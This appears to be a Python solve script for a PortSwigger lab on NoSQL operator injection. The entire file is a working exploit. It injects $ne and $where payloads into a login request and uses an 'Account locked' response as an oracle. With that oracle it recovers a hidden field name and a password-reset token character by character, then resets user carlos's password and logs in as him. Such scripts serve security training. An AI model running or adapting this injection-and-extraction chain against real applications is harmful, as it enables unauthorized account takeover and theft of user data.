#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: Exploiting NoSQL operator injection to extract unknown fields.

1. Discovers unknown field name via Object.keys(this)[N].match() injection.
2. Confirms field name on /forgot-password.
3. Extracts field value character by character.
4. Resets carlos's password and logs in.

Prerequisites: visit /forgot-password and submit 'carlos' before running
to ensure the resetPwdToken field exists on the user document.
"""

import re
import sys
import string
import requests
import urllib3

urllib3.disable_warnings()

NEW_PASSWORD = "hacked123"
NAME_CHARSET = string.ascii_lowercase + string.digits + string.ascii_uppercase + "_"
TOKEN_CHARSET = string.digits + "abcdef" + string.ascii_lowercase[6:] + string.ascii_uppercase + "-_"
KNOWN_FIELDS = {"_id", "username", "password", "email", "role"}


def make_session(lab_host: str) -> requests.Session:
    s = requests.Session()
    s.verify = False
    s.base = f"https://{lab_host}"
    return s


def inject(session, where_clause: str) -> bool:
    resp = session.post(
        f"{session.base}/login",
        json={"username": "carlos", "password": {"$ne": "invalid"}, "$where": where_clause},
    )
    return "Account locked" in resp.text


def extract_string(session, template_fn, charset, max_len=50, label="") -> str:
    result = ""
    for pos in range(max_len):
        found = False
        for char in charset:
            escaped = re.escape(char).replace("/", "\\/")
            if inject(session, template_fn(pos, escaped)):
                result += char
                print(f"  [{label}] pos {pos}: {char!r}  ->  {result}", flush=True)
                found = True
                break
        if not found:
            break
    return result


def find_token_field(session) -> str:
    for idx in range(10):
        name = extract_string(
            session,
            lambda pos, char, i=idx: f"Object.keys(this)[{i}].match('^.{{{pos}}}{char}.*')",
            NAME_CHARSET,
            label=f"keys[{idx}]",
        )
        if name and name not in KNOWN_FIELDS:
            print(f"\n[+] Unknown field at index {idx}: {name!r}", flush=True)
            return name
    return ""


def confirm_field(session, field_name: str) -> bool:
    resp = session.get(f"{session.base}/forgot-password", params={field_name: "invalid"})
    return "Invalid token" in resp.text


def extract_token(session, field_name: str) -> str:
    return extract_string(
        session,
        lambda pos, char: f"this.{field_name}.match('^.{{{pos}}}{char}.*')",
        TOKEN_CHARSET,
        label="token",
    )


def reset_password(session, field_name: str, token: str) -> bool:
    resp = session.get(f"{session.base}/forgot-password", params={field_name: token})
    if "Invalid token" in resp.text:
        print("[-] Token invalid or expired.")
        return False

    csrf = re.search(r'name="csrf" value="([^"]+)"', resp.text)
    csrf_token = csrf.group(1) if csrf else ""

    resp2 = session.post(
        f"{session.base}/forgot-password",
        params={field_name: token},
        data={
            "csrf": csrf_token,
            "username": "carlos",
            field_name: token,
            "new-password-1": NEW_PASSWORD,
            "new-password-2": NEW_PASSWORD,
        },
        allow_redirects=True,
    )
    return resp2.status_code == 200 and "Invalid" not in resp2.text


def login_as_carlos(session) -> bool:
    resp = session.post(
        f"{session.base}/login",
        json={"username": "carlos", "password": NEW_PASSWORD},
        allow_redirects=True,
    )
    return "/my-account" in resp.url


def main():
    if len(sys.argv) < 2:
        print("Usage: solve.py <lab-host>")
        sys.exit(1)

    session = make_session(sys.argv[1])

    print("[*] Discovering unknown field name...", flush=True)
    field_name = find_token_field(session)
    if not field_name:
        print("[-] Could not find unknown field. Did you trigger the password reset first?")
        sys.exit(1)

    print(f"\n[*] Confirming field '{field_name}' on /forgot-password...", flush=True)
    if confirm_field(session, field_name):
        print("[+] Confirmed — 'Invalid token' response.", flush=True)

    print(f"\n[*] Extracting token value...", flush=True)
    token = extract_token(session, field_name)
    print(f"\n[+] Token: {token}", flush=True)

    print(f"\n[*] Resetting carlos's password to '{NEW_PASSWORD}'...", flush=True)
    if reset_password(session, field_name, token):
        print("[+] Password reset successful.", flush=True)
    else:
        print("[-] Reset may have failed — trying login anyway.", flush=True)

    print(f"\n[*] Logging in as carlos...", flush=True)
    if login_as_carlos(session):
        print("[+] Logged in! Lab solved.")
    else:
        print(f"[-] Login failed. Try manually: carlos / {NEW_PASSWORD}")


if __name__ == "__main__":
    main()
